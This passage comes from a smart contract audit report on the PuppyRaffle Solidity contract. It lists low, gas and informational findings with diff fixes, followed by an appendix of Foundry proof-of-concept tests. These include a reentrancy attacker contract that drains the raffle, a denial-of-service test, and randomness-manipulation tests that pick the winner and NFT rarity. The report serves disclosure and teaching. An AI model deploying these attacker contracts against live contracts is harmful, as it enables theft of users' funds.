NOTE: as the contract is currently written, it is also possible for an attacker to brick new player entry by setting up the `PuppyRaffle::players` array, via raffle entry and/or refunds, with 2 `address(0)` entries. When there are 2 array items that are `address(0)`, new player entry will fail on `require(players[i] != players[j], "PuppyRaffle: Duplicate player");`. Finding H-3 notes this and, if implemented, fixes it as part of the DoS attack mitigation; `TestDoSAttack::test_double_refund_attack()` highlights the bug in action.

**Impact:** Gas fees are wasted on each reverted `PuppyRaffle::selectWinner()` call.

**Proof of Concept:** See the full test file in [Appendix A.9](#a9-test-file--testtestzeroaddressissuetsol). Then run:
```
forge test --mt test_zero_address_winner_fails
```

**Recommended Mitigation:** Test against address 0 during winner selection and re-select winner if necessary

```diff
    function selectWinner() external {
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
        require(players.length >= 4, "PuppyRaffle: Need at least 4 players");
+       address winner = address(0);
+       while(winner == address(0)) {
            uint256 winnerIndex =
                uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
+           winner = players[winnerIndex];
+       }
-       address winner = players[winnerIndex];
        uint256 totalAmountCollected = players.length * entranceFee;
        uint256 prizePool = (totalAmountCollected * 80) / 100;

        ...
    }
```

Optional but recommended
```diff
    function enterRaffle(address[] memory newPlayers) public payable {
        require(msg.value == entranceFee * newPlayers.length, "PuppyRaffle: Must send enough to enter raffle");
        for (uint256 i = 0; i < newPlayers.length; i++) {
+           require(newPlayers[i] != address(0), "PuppyRaffle: address(0) is not a valid player");
            players.push(newPlayers[i]);
        }

        ...
    }
```

### [L-2] `PuppyRaffle::getActivePlayerIndex(address)` returns 0 when the player address is not in the `PuppyRaffle::players` array; index 0 is a valid index so it's not possible to tell if a user is really active when 0 is returned.

**Description:** The first index of an array is index 0, so a user that is returned the 0 value won't know if they are the first player (actual index 0) or if they are inactive (returned 0 for not being in the array).

```solidity
    function getActivePlayerIndex(address player) external view returns (uint256) {
        for (uint256 i = 0; i < players.length; i++) {
            if (players[i] == player) {
                return i;
            }
        }
        return 0;
    }
```

**Impact:** A user won't know if they are really inactive or not when returned a value of 0.

**Proof of Concept:** See the full test file in [Appendix A.10](#a10-test-file--testtestzeroreturntsol). Then run:
```
forge test --mt test_zero_return
```

**Recommended Mitigation:** Return -1 for inactive players
```diff
+   function getActivePlayerIndex(address player) external view returns (int256) {
-   function getActivePlayerIndex(address player) external view returns (uint256) {
        for (uint256 i = 0; i < players.length; i++) {
            if (players[i] == player) {
+               return int256(i);
-               return i;
            }
        }
+       return -1;
-       return 0;
    }
```

Optional recommendation that slightly changes the execution of the contract
```diff
    function getActivePlayerIndex(address player) external view returns (uint256) {
        for (uint256 i = 0; i < players.length; i++) {
            if (players[i] == player) {
                return i;
            }
        }
+       revert("PuppyRaffle: Player is not active");
-       return 0;
    }
```

### [L-3] Randomness of rarity selection in `PuppyRaffle::selectWinner()` is built on on-chain metrics like winner selection; rarity selection can be manipulated in the same way as winner selection

**Description:** On-chain metrics are deterministic and can be manipulated in a user's favor; they can send a winner selection transaction designed to make sure they get the rarity they desire.

```solidity
    uint256 fee = (totalAmountCollected * 20) / 100;
    totalFees = totalFees + uint64(fee);

    uint256 tokenId = totalSupply();

    // We use a different RNG calculate from the winnerIndex to determine rarity
    uint256 rarity = uint256(keccak256(abi.encodePacked(msg.sender, block.difficulty))) % 100;
    if (rarity <= COMMON_RARITY) {
        tokenIdToRarity[tokenId] = COMMON_RARITY;
    } else if (rarity <= COMMON_RARITY + RARE_RARITY) {
        tokenIdToRarity[tokenId] = RARE_RARITY;
    } else {
        tokenIdToRarity[tokenId] = LEGENDARY_RARITY;
    }

    delete players;
```

**Impact:** NFT rarity received can be manipulated

**Proof of Concept:** The `test_rarity_manipulation` test (added to the weak-randomness suite) is included in [Appendix A.5](#a5-test-file--testtestweakrandomnessattackstsol). Then run:
```
forge test --mt test_rarity_manipulation
```

**Recommended Mitigation:** Use the same randomness generator that is chosen for the H-4 mitigation.

## Gas

### [G-1] `PuppyRaffle::raffleDuration` never changes but is not marked as `immutable`; gas costs are higher for storage variables.

**Description:** Immutable variables are not stored in an on-chain storage slot, they are stored in the contract bytecode, therefore, viewing them requires a PUSH operation, not an SLOAD operation, resulting in significant gas savings

**Impact:** Variables that don't change that aren't marked as `immutable` or `constant` require more gas when retrieved.

**Proof of Concept:** See the full test file in [Appendix A.11](#a11-test-file--testtestgascoststsol). Then run:
```
forge test --mt test_gas_costs -vvv
```

**Recommended Mitigation:** Make raffleDuration immutable
```diff
    address[] public players;
+   uint256 public immutable raffleDuration;
-   uint256 public raffleDuration;
    uint256 public raffleStartTime;
```

### [G-2] NFT image URIs are constants but not marked as such; gas costs are higher for storage variables.

**Description:** Constants are not stored in an on-chain storage slot, they are stored in the contract bytecode, therefore, viewing them requires a PUSH operation, not an SLOAD operation, resulting in significant gas savings

**Impact:** Variables that don't change that aren't marked as `immutable` or `constant` require more gas when retrieved.

**Proof of Concept:** See finding `G-1`

**Recommended Mitigation:** Make the URIs constants
```diff
    // Stats for the common puppy (pug)
+   string private constant COMMON_IMAGE_URI = "ipfs://QmSsYRx3LpDAb1GZQm7zZ1AuHZjfbPkD6J7s9r41xu1mf8";
-   string private commonImageUri = "ipfs://QmSsYRx3LpDAb1GZQm7zZ1AuHZjfbPkD6J7s9r41xu1mf8";
    uint256 public constant COMMON_RARITY = 70;
    string private constant COMMON = "common";

    // Stats for the rare puppy (st. bernard)
+   string private constant RARE_IMAGE_URI = "ipfs://QmUPjADFGEKmfohdTaNcWhp7VGk26h5jXDA7v3VtTnTLcW";
-   string private rareImageUri = "ipfs://QmUPjADFGEKmfohdTaNcWhp7VGk26h5jXDA7v3VtTnTLcW";
    uint256 public constant RARE_RARITY = 25;
    string private constant RARE = "rare";

    // Stats for the legendary puppy (shiba inu)
+   string private constant LEGENDARY_IMAGE_URI = "ipfs://QmYx6GsYAKnNzZ9A6NvEKV9nf1VaDzJrqDR23Y8YSkebLU";
-   string private legendaryImageUri = "ipfs://QmYx6GsYAKnNzZ9A6NvEKV9nf1VaDzJrqDR23Y8YSkebLU";
    uint256 public constant LEGENDARY_RARITY = 5;
    string private constant LEGENDARY = "legendary";
```

### [G-3] `PuppyRaffle::enterRaffle(address[])`, `PuppyRaffle::getActivePlayerIndex(address)`, and `PuppyRaffle::_isActivePlayer()` use expensive `For` loops without caching.

**Description:** Every operation in a smart contract costs gas; `For` loops that iterate through arrays multiply costs for each run through the loop. Values can be cached instead of pulled from storage on each iteration.

**Impact:** Pulling values inside each `For` loop iteration costs users a lot of gas

**Proof of Concept:** See `G-1`

**Recommended Mitigation:** `PuppyRaffle::enterRaffle(address[])` should be refactored following the `H-3` recommendation. `PuppyRaffle::_isActivePlayer()` is not actually used so could be removed (see `I-5`). `PuppyRaffle::getActivePlayerIndex(address)` could be refactored to use mappings as well, but that would require a more intensive and involved refactoring; at the very least it should be refactored as such:

```diff
        // Check for duplicates gas/DoS attack vector & loop will fail when 2 refunds are issued
+       uint256 playersLength = players.length;
+       for (uint256 i = 0; i < playersLength - 1; i++) {
-       for (uint256 i = 0; i < players.length - 1; i++) {
+           for (uint256 j = i + 1; j < playersLength; j++) {
-           for (uint256 j = i + 1; j < players.length; j++) {
                require(players[i] != players[j], "PuppyRaffle: Duplicate player");
            }
        }
        emit RaffleEnter(newPlayers);
```

Same solution for `PuppyRaffle::enterRaffle(address[])`, and `PuppyRaffle::_isActivePlayer()` if not implementing other finding recommendations.

### [G-4] Functions declared `public` aren't used locally so should be declared `external`

**Description:** `external` functions cost less to call than `public` functions

**Impact:** Function calls cost more than they should

**Proof of Concept:** The `test_function_gas_costs` test (added to the gas-costs suite) is included in [Appendix A.11](#a11-test-file--testtestgascoststsol). Then run:
```
forge test --mt test_function_gas_costs
```

**Recommended Mitigation:** Change the following functions to `external`

- `PuppyRaffle::enterRaffle(address[])`
- `PuppyRaffle::refund(uint256)`

### [G-5] `PuppyRaffle::enterRaffle(address[])` emits the `PuppyRaffle::RaffleEnter(address[])` event even when the `newPlayers` array is empty; costing extra gas for no reason.

**Description:** There's no reason to emit an event when `PuppyRaffle::enterRaffle(address[])` is called with an empty `newPlayers` array; it just wastes extra gas for an already wasteful transaction.

**Impact:** Unnecessary gas costs

**Recommended Mitigation:** Wrap event emission in `if` statement.
```diff
+   if(newPlayers.length > 0) {emit RaffleEnter(newPlayers);}
-   emit RaffleEnter(newPlayers);
```

## Informational

### [I-1] Unspecific Solidity Pragma

**Description:** Allowing for different versions of Solidity can have unintended consequences for the code when compiled by different compiler versions

**Recommended Mitigation:** Consider using a specific version of Solidity in your contracts instead of a wide version. For example, instead of `pragma solidity ^0.7.6;`, use `pragma solidity 0.7.6;` if version `0.7.6` is a hard requirement. It is recommended that you use a more recent version (`0.8.35` is the most recent) for minimizing noted issues like the overflow issue noted above.

### [I-2] Missing `address(0)` check allows for fee withdraw to dead address

**Description:** `PuppyRaffle::constructor(uint256, address, uint256)` does not check the address parameter against address(0)

```solidity
    constructor(uint256 _entranceFee, address _feeAddress, uint256 _raffleDuration) ERC721("Puppy Raffle", "PR") {
        entranceFee = _entranceFee;
        feeAddress = _feeAddress;
        raffleDuration = _raffleDuration;
        raffleStartTime = block.timestamp;

        rarityToUri[COMMON_RARITY] = commonImageUri;
        rarityToUri[RARE_RARITY] = rareImageUri;
        rarityToUri[LEGENDARY_RARITY] = legendaryImageUri;

        rarityToName[COMMON_RARITY] = COMMON;
        rarityToName[RARE_RARITY] = RARE;
        rarityToName[LEGENDARY_RARITY] = LEGENDARY;
    }
```

**Impact:** Funds could be lost if address is set to `address(0)` and not changed before fee withdraw.

**Recommended Mitigation:** Validate parameter input
```diff
    constructor(uint256 _entranceFee, address _feeAddress, uint256 _raffleDuration) ERC721("Puppy Raffle", "PR") {
        entranceFee = _entranceFee;
+       require(_feeAddress != address(0), "PuppyRaffle: address(0)");
        feeAddress = _feeAddress;
        raffleDuration = _raffleDuration;
        raffleStartTime = block.timestamp;

        rarityToUri[COMMON_RARITY] = commonImageUri;
        rarityToUri[RARE_RARITY] = rareImageUri;
        rarityToUri[LEGENDARY_RARITY] = legendaryImageUri;

        rarityToName[COMMON_RARITY] = COMMON;
        rarityToName[RARE_RARITY] = RARE;
        rarityToName[LEGENDARY_RARITY] = LEGENDARY;
    }
```

### [I-3] `PuppyRaffle::selectWinner()` doesn't follow CEI best practices

**Description:** All code should follow the Checks, Effects, Interactions workflow

**Recommended Mitigation:** Minting should happen before making external call to transfer prize pool
```diff
    delete players;
    raffleStartTime = block.timestamp;
    previousWinner = winner;
+   _safeMint(winner, tokenId);
    (bool success,) = winner.call{value: prizePool}("");
    require(success, "PuppyRaffle: Failed to send prize pool to winner");
-   _safeMint(winner, tokenId);
```

### [I-4] `PuppyRaffle::selectWinner()` doesn't follow Magic Number best practices

**Description:** Raw numbers in code can be confusing and are less readable than using constants

**Recommended Mitigation:** Replace raw numbers with constants
```diff
    // We do some storage packing to save gas
    address public feeAddress;
    uint64 public totalFees = 0;
+   uint256 public constant WINNER_PERCENTAGE = 80;
+   uint256 public constant PROTOCOL_PERCENTAGE = 20;
+   uint256 public constant PRECISION = 100;
```

```diff
    uint256 totalAmountCollected = players.length * entranceFee;
+   uint256 prizePool = (totalAmountCollected * WINNER_PERCENTAGE) / PRECISION;
+   uint256 fee = (totalAmountCollected * PROTOCOL_PERCENTAGE) / PRECISION;
-   uint256 prizePool = (totalAmountCollected * 80) / 100;
-   uint256 fee = (totalAmountCollected * 20) / 100;
    totalFees = totalFees + uint64(fee);
```

### [I-5] Unused internal function

**Description:** `PuppyRaffle::_isActivePlayer()` is not used in the contract and is marked as internal so it can't be called by players

**Impact:** Unnecessary code bloat and unnecessary gas costs on deployment

**Recommended Mitigation:** If the functionality is wanted for external use for players then it could be marked as external, or even better implemented after/in conjunction with the recommendation from finding `H-3` to limit gas costs; otherwise, it should be removed.

### [I-6] Missing events and no indexed values for existing events

**Description:** There are no events for winner selection or fee withdraw and the existing events don't have indexed values.

**Impact:** The winner selection and fee withdraws can't be traced via events after the fact and it will cost more gas to trace the other events without indexed values.

**Recommended Mitigation:**
```diff
    event RaffleEnter(address[] newPlayers);
+   event RaffleRefunded(address indexed player);
+   event FeeAddressChanged(address indexed newFeeAddress);
-   event RaffleRefunded(address player);
-   event FeeAddressChanged(address newFeeAddress);
+   event WinnerSelected(address indexed winner);
+   event FeesWithdraw(address indexed withdrawAddress);
```

```diff
    delete players;
    raffleStartTime = block.timestamp;
    previousWinner = winner;
+   emit WinnerSelected(winner);
    (bool success,) = winner.call{value: prizePool}("");
    require(success, "PuppyRaffle: Failed to send prize pool to winner");
    _safeMint(winner, tokenId);
```

```diff
    function withdrawFees() external {
        require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
        uint256 feesToWithdraw = totalFees;
        totalFees = 0;
+       emit FeesWithdraw(feeAddress);
        (bool success,) = feeAddress.call{value: feesToWithdraw}("");
        require(success, "PuppyRaffle: Failed to withdraw fees");
    }
```

### [I-7] Better naming conventions would make contract more readable

**Description:** Naming state variables with prefixes would make contract more readable

**Recommended Mitigation:** Make the following prefix additions to state variables

- `i_` for immutable variables
- `s_` for any variable that is neither constant or immutable

# Additional Comments

The following are open questions and observations for the protocol team, not vulnerabilities:

- There is a `PuppyRaffle::previousWinner` state variable and it is set when a winner is selected. Is this supposed to be used for something like preventing a winner from winning twice (should prevent them from entering as well if so)? If not, consider removing to save on gas.
- Anyone can call the select winner function. Is this the desired functionality? Using a stronger randomness generator will help eliminate manipulation but so would restricting calling `PuppyRaffle::selectWinner()` to only the contract owner.
- Anyone can call `PuppyRaffle::withdrawFees()`. Is this the desired functionality? Fee withdraw may have almost no window for execution if a user calls select winner and they or another user immediately enters into the new raffle. Maybe this should be called on every winner selection to prevent locking fees if it's truly a requirement that fees not be withdrawn while there are active players.
- `PuppyRaffle::selectWinner()` does not enforce the described rarity values of 70, 25, and 5. It's possible that the actual rarities for the first 100 NFTs minted is 60, 30, 10 or even 100, 0, 0. If these outcomes aren't acceptable then the logic for determining the NFT rarity needs to be redesigned.

# Appendix A: Proof-of-Concept Test Files

The following are the full source files for the proofs of concept referenced in the findings above.

## A.1 Attacker Contract — `src/ReentrantAttacker.sol`

```solidity
// SPDX-License-Identifier: UNLICENSED

pragma solidity ^0.7.6;

import { PuppyRaffle } from './PuppyRaffle.sol';

contract ReentrantAttacker {
    PuppyRaffle target;

    constructor(address _targetAddress) {
        target = PuppyRaffle(_targetAddress);
    }

    function becomePlayer() external {
        address[] memory attacker = new address[](1);
        attacker[0] = address(this);
        target.enterRaffle{value: 1e18}(attacker);
    }

    function fundAttacker() external payable {}

    function attack() external {
        uint256 index = target.getActivePlayerIndex(address(this));
        target.refund(index);
    }

    receive() external payable {
        if(address(target).balance > 0){
            uint256 index = target.getActivePlayerIndex(address(this));
            target.refund(index);
        }
    }
}
```

## A.2 Test File — `test/TestReentrantAttack.t.sol`

```solidity
// SPDX-License-Identifier: MIT

pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console} from "forge-std/Test.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";
import {ReentrantAttacker} from "../src/ReentrantAttacker.sol";

contract TestReentrantAttack is Test {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee = 1e18;
    address playerOne = address(1);
    address playerTwo = address(2);
    address playerThree = address(3);
    address feeAddress = address(99);
    uint256 duration = 1 days;

    ReentrantAttacker reentrantAttacker;

    function setUp() public {
        puppyRaffle = new PuppyRaffle(
            entranceFee,
            feeAddress,
            duration
        );

        reentrantAttacker = new ReentrantAttacker(
            address(puppyRaffle)
        );
    }

    function test_reentrant_attack() public {
        // Set up raffle with 3 players (3 ETH)
        address[] memory players = new address[](3);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        puppyRaffle.enterRaffle{value: entranceFee * 3}(players);
        assertEq(address(puppyRaffle).balance, entranceFee * 3);

        // Fund attacker contract (1 ETH)
        reentrantAttacker.fundAttacker{value: entranceFee}();
        assertEq(address(reentrantAttacker).balance, entranceFee);

        // Add contract as player in raffle (4 ETH in raffle)
        reentrantAttacker.becomePlayer();
        assertEq(address(puppyRaffle).balance, entranceFee * 4);

        // Attack raffle and assert that attacker drained raffle
        reentrantAttacker.attack();
        assertEq(address(puppyRaffle).balance, 0);
        assertEq(address(reentrantAttacker).balance, entranceFee * 4);
    }
}
```

## A.3 Test File — `test/TestDownCastAttack.t.sol`

```solidity
// SPDX-License-Identifier: MIT

pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console2} from "forge-std/Test.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";

contract TestDownCastAttack is Test {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee = 25e18;
    address player1 = address(1);
    address player2 = address(2);
    address player3 = address(3);
    address player4 = address(4);
    address feeAddress = address(99);
    uint256 duration = 1 days;

    function setUp() public {
        puppyRaffle = new PuppyRaffle(
            entranceFee,
            feeAddress,
            duration
        );
    }

    function test_down_cast_attack() public {
        // Set up raffle with 4 players (100 ETH)
        address[] memory players = new address[](4);
        players[0] = player1;
        players[1] = player2;
        players[2] = player3;
        players[3] = player4;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);
        assertEq(address(puppyRaffle).balance, 100e18);

        // Advance time past raffle duration and select winner
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        puppyRaffle.selectWinner();

        // Totalfees should be 20 ETH (20% of 100 ETH); assert total fees are less than expected
        uint256 totalFees = puppyRaffle.totalFees();
        uint256 expectedFees = (4 * entranceFee * 20) / 100;
        assertLt(totalFees, expectedFees);

        // Withdraw fees and assert that withdraws fail because
        // address(this).balance != uint256(totalFees)
        vm.expectRevert();
        puppyRaffle.withdrawFees();
    }

    function test_overflow() public {
        // Demonstrate uint64 overflow (max value is 2^64 - 1)
        uint64 currentFees = type(uint64).max;
        uint64 fees = 10;
        uint64 totalFees = currentFees + fees;

        console2.log('totalFees', uint256(totalFees));
        assertLt(uint256(totalFees), uint256(currentFees));
        assertLt(uint256(totalFees), uint256(fees));
    }
}
```

## A.4 Test File — `test/TestDoSAttack.t.sol`

```solidity
// SPDX-License-Identifier: MIT

pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console2} from "forge-std/Test.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";
import {ReentrantAttacker} from "../src/ReentrantAttacker.sol";

contract TestDoSAttack is Test {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee = 25e18;
    address player1 = address(1);
    address player2 = address(2);
    address player3 = address(3);
    address player4 = address(4);
    address feeAddress = address(99);
    uint256 duration = 1 days;

    function setUp() public {
        puppyRaffle = new PuppyRaffle(
            entranceFee,
            feeAddress,
            duration
        );
    }

    function test_gas_costs() public {
        // Loop over 100 individual entrants and see gas cost difference between entrant 10 and 100
        for (uint256 i; i < 100; i++) {
            address[] memory players = new address[](1);
            players[0] = address(i);

            if(i == 10 || i == 99) {
                uint256 gasStart = gasleft();

                puppyRaffle.enterRaffle{ value: entranceFee }(players);

                uint256 gasEnd = gasleft();
                uint256 gasUsed = gasStart - gasEnd;

                console2.log('Player ', i);
                console2.log('Gas used:', gasUsed);
            } else {
                puppyRaffle.enterRaffle{ value: entranceFee }(players);
            }
        }
    }

    function test_dos_attack() public {
        // Loop over 197 entrants
        // ETH tx gas limit is approx 16.77M; entrant 196's gas is approx 16.03M
        // Entrant 197 is denied entry because the gas cost is > tx gas limit
        for (uint256 i; i < 197; i++) {
            address[] memory players = new address[](1);
            players[0] = address(i);

            if(i == 195) {
                uint256 gasStart = gasleft();

                puppyRaffle.enterRaffle{ value: entranceFee }(players);

                uint256 gasEnd = gasleft();
                uint256 gasUsed = gasStart - gasEnd;

                console2.log('Player ', i + 1);
                console2.log('Gas used:', gasUsed);
            } else if(i == 196) {
                vm.expectRevert();
                puppyRaffle.enterRaffle{ value: entranceFee }(players);
            } else {
                puppyRaffle.enterRaffle{ value: entranceFee }(players);
            }
        }
    }

    function test_double_refund_attack() public {
        // Setup raffle with 4 players
        address[] memory players = new address[](4);
        players[0] = address(1);
        players[1] = address(2);
        players[2] = address(3);
        players[3] = address(4);
        puppyRaffle.enterRaffle{ value: entranceFee * 4 }(players);

        // Refund first 2 players
        vm.prank(players[0]);
        puppyRaffle.refund(0);
        assertEq(puppyRaffle.players(0), address(0));

        vm.prank(players[1]);
        puppyRaffle.refund(1);
        assertEq(puppyRaffle.players(1), address(0));

        // Verify adding a legit new player fails
        address[] memory newPlayer = new address[](1);
        newPlayer[0] = address(5);

        vm.expectRevert("PuppyRaffle: Duplicate player");
        puppyRaffle.enterRaffle{ value: entranceFee }(newPlayer);
    }
}
```

## A.5 Test File — `test/TestWeakRandomnessAttacks.t.sol`

```solidity
// SPDX-License-Identifier: MIT

pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console2} from "forge-std/Test.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";

contract TestWeakRandomnessAttacks is Test {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee = 1e18;
    address playerOne = address(1);
    address playerTwo = address(2);
    address playerThree = address(3);
    address playerFour = address(4);
    address feeAddress = address(99);
    uint256 duration = 1 days;

    function setUp() public {
        puppyRaffle = new PuppyRaffle(
            entranceFee,
            feeAddress,
            duration
        );
    }

    function test_select_winner_1() public {
        // Set up raffle for winner selection (4 players & duration passed)
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        // Loop through addresses until the desired winner's index is found
        // Then submit transaction to select winner using that address
        bool isWinner = false;
        for(uint256 i = 0; isWinner == false; i++) {
            uint256 winnerIndex = uint256(keccak256(abi.encodePacked(address(i), block.timestamp, block.difficulty))) % players.length;
            console2.log('Index', winnerIndex);
            if(winnerIndex == 0) {
                vm.prank(address(i));
                puppyRaffle.selectWinner();
                isWinner = true;
            }
        }

        // Validate our desired winning address has been saved as the 'previousWinner'
        assertEq(puppyRaffle.previousWinner(), address(1));
    }

    function test_select_winner_2() public {
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        bool isWinner = false;
        for(uint256 i = 0; isWinner == false; i++) {
            uint256 winnerIndex = uint256(keccak256(abi.encodePacked(address(i), block.timestamp, block.difficulty))) % players.length;
            console2.log('Index', winnerIndex);
            if(winnerIndex == 1) {
                vm.prank(address(i));
                puppyRaffle.selectWinner();
                isWinner = true;
            }
        }

        assertEq(puppyRaffle.previousWinner(), address(2));
    }

    function test_select_winner_3() public {
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        bool isWinner = false;
        for(uint256 i = 0; isWinner == false; i++) {
            uint256 winnerIndex = uint256(keccak256(abi.encodePacked(address(i), block.timestamp, block.difficulty))) % players.length;
            console2.log('Index', winnerIndex);
            if(winnerIndex == 2) {
                vm.prank(address(i));
                puppyRaffle.selectWinner();
                isWinner = true;
            }
        }

        assertEq(puppyRaffle.previousWinner(), address(3));
    }

    function test_select_winner_4() public {
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        bool isWinner = false;
        for(uint256 i = 0; isWinner == false; i++) {
            uint256 winnerIndex = uint256(keccak256(abi.encodePacked(address(i), block.timestamp, block.difficulty))) % players.length;
            console2.log('Index', winnerIndex);
            if(winnerIndex == 3) {
                vm.prank(address(i));
                puppyRaffle.selectWinner();
                isWinner = true;
            }
        }

        assertEq(puppyRaffle.previousWinner(), address(4));
    }

    // Added for L-3
    function test_rarity_manipulation() public {
        // Set up raffle for winner selection (4 players & duration passed)
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        // Loop through addresses until the desired rarity is found
        // Then submit transaction to select winner using that address
        bool isWantedRarity = false;
        for(uint256 i = 0; isWantedRarity == false; i++) {
            uint256 rarity = uint256(keccak256(abi.encodePacked(address(i), block.difficulty))) % 100;
            console2.log('Rarity', rarity);
            if(rarity >= 95) {
                vm.prank(address(i));
                puppyRaffle.selectWinner();
                isWantedRarity = true;
            }
        }

        // Verify token's rarity is legendary
        assertEq(puppyRaffle.tokenIdToRarity(0), puppyRaffle.LEGENDARY_RARITY());
    }
}
```

## A.6 Test File — `test/TestPlayersLengthAttack.t.sol`

```solidity
// SPDX-License-Identifier: MIT

pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console2} from "forge-std/Test.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";
import {ReentrantAttacker} from "../src/ReentrantAttacker.sol";

contract TestPlayersLengthAttack is Test {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee = 1e18;
    address player1 = address(1);
    address player2 = address(2);
    address player3 = address(3);
    address player4 = address(4);
    address feeAddress = address(99);
    uint256 duration = 1 days;

    function setUp() public {
        puppyRaffle = new PuppyRaffle(
            entranceFee,
            feeAddress,
            duration
        );
    }

    function test_raffle_completion_attack(uint256 previousRaffleCompletions, uint256 activePlayers) public {
        // Set bounds for players and completed raffles to avoid network limitations like max tx gas limit
        previousRaffleCompletions = bound(previousRaffleCompletions, 0, 10);
        activePlayers = bound(activePlayers, 4, 156);

        address[] memory players = new address[](4);
        players[0] = player1;
        players[1] = player2;
        players[2] = player3;
        players[3] = player4;

        // Run X amount of raffles (generate random protocol fee amounts attacker needs to account for)
        for(uint256 i; i < previousRaffleCompletions; i++) {
            puppyRaffle.enterRaffle{ value: entranceFee * 4 }(players);
            vm.warp(block.timestamp + duration + 1);
            vm.roll(block.number + 1);
            puppyRaffle.selectWinner();
        }

        /* Attack contract by determining how long players.length needs to be to cause a revert
        for lack of funds and entering/requesting refunds until lenth reaches target */
        // Setup raffle with random amount of active players
        address[] memory currentPlayers = new address[](activePlayers);
        for(uint256 i; i < activePlayers; i++) {
            currentPlayers[i] = address(i + 1);
        }
        puppyRaffle.enterRaffle{ value: entranceFee * activePlayers }(currentPlayers);

        uint256 payablePlayers = (address(puppyRaffle).balance * 100) / entranceFee;
        uint256 playersLengthNeeded = (payablePlayers / 80) + 1;

        // Get players array length the long way
        address attacker = address(200);
        vm.deal(attacker, 100 ether);
        address[] memory attackerEntry = new address[](1);
        attackerEntry[0] = attacker;

        vm.startPrank(attacker);
        puppyRaffle.enterRaffle{ value: entranceFee }(attackerEntry);
        uint256 playersLength = puppyRaffle.getActivePlayerIndex(attacker) + 1;
        puppyRaffle.refund(playersLength - 1);
        vm.stopPrank();

        // Enter enough times to push players.length to the required size
        for(uint256 i = playersLength; i < playersLengthNeeded; i++) {
            address attacker = address(200 + i);
            vm.deal(attacker, 100 ether);
            address[] memory attackerEntry = new address[](1);
            attackerEntry[0] = attacker;

            vm.prank(attacker);
            puppyRaffle.enterRaffle{ value: entranceFee }(attackerEntry);
        }

        // Request refunds for all attacker entries
        for(uint i = playersLength; i < playersLengthNeeded; i++) {
            address attacker = address(200 + i);
            vm.deal(attacker, 1 ether);
            address[] memory attackerEntry = new address[](1);
            attackerEntry[0] = attacker;

            uint256 index = puppyRaffle.getActivePlayerIndex(attacker);
            vm.prank(attacker);
            puppyRaffle.refund(index);
        }

        // Verify raffle completion fails
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        vm.expectRevert("PuppyRaffle: Failed to send prize pool to winner");
        puppyRaffle.selectWinner();
    }

    function test_less_than_four_players_raffle_completion() public {
        // Complete first raffle with 4 players
        address[] memory players = new address[](4);
        players[0] = player1;
        players[1] = player2;
        players[2] = player3;
        players[3] = player4;
        puppyRaffle.enterRaffle{ value: entranceFee * 4 }(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        puppyRaffle.selectWinner();

        // Now that we have extra balance because of the 20% protocol fees from the first raffle
        // the second raffle can be completed with only 3 active players
        puppyRaffle.enterRaffle{ value: entranceFee * 4 }(players);

        // Refund a user
        vm.prank(address(1));
        puppyRaffle.refund(0);

        // Manipulate winner selection so address(0) isn't the selected winner
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        bool isValidWinner = false;
        uint256 addressNum;
        for(uint256 i = 0; isValidWinner == false; i++) {
            uint256 winnerIndex = uint256(keccak256(abi.encodePacked(address(i), block.timestamp, block.difficulty))) % players.length;
            if(winnerIndex > 0 && winnerIndex <= 3) {
                console2.log('winning index: ', winnerIndex);
                console2.log('winning address: ', players[winnerIndex]);

                addressNum = i;
                isValidWinner = true;
            }
        }

        // Finish raffle with only 3 active users
        vm.prank(address(addressNum));
        puppyRaffle.selectWinner();
    }
}
```

## A.7 Test File — `test/TestSelfDestructAttack.t.sol`

```solidity
// SPDX-License-Identifier: MIT

pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console2} from "forge-std/Test.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";

contract Attacker {
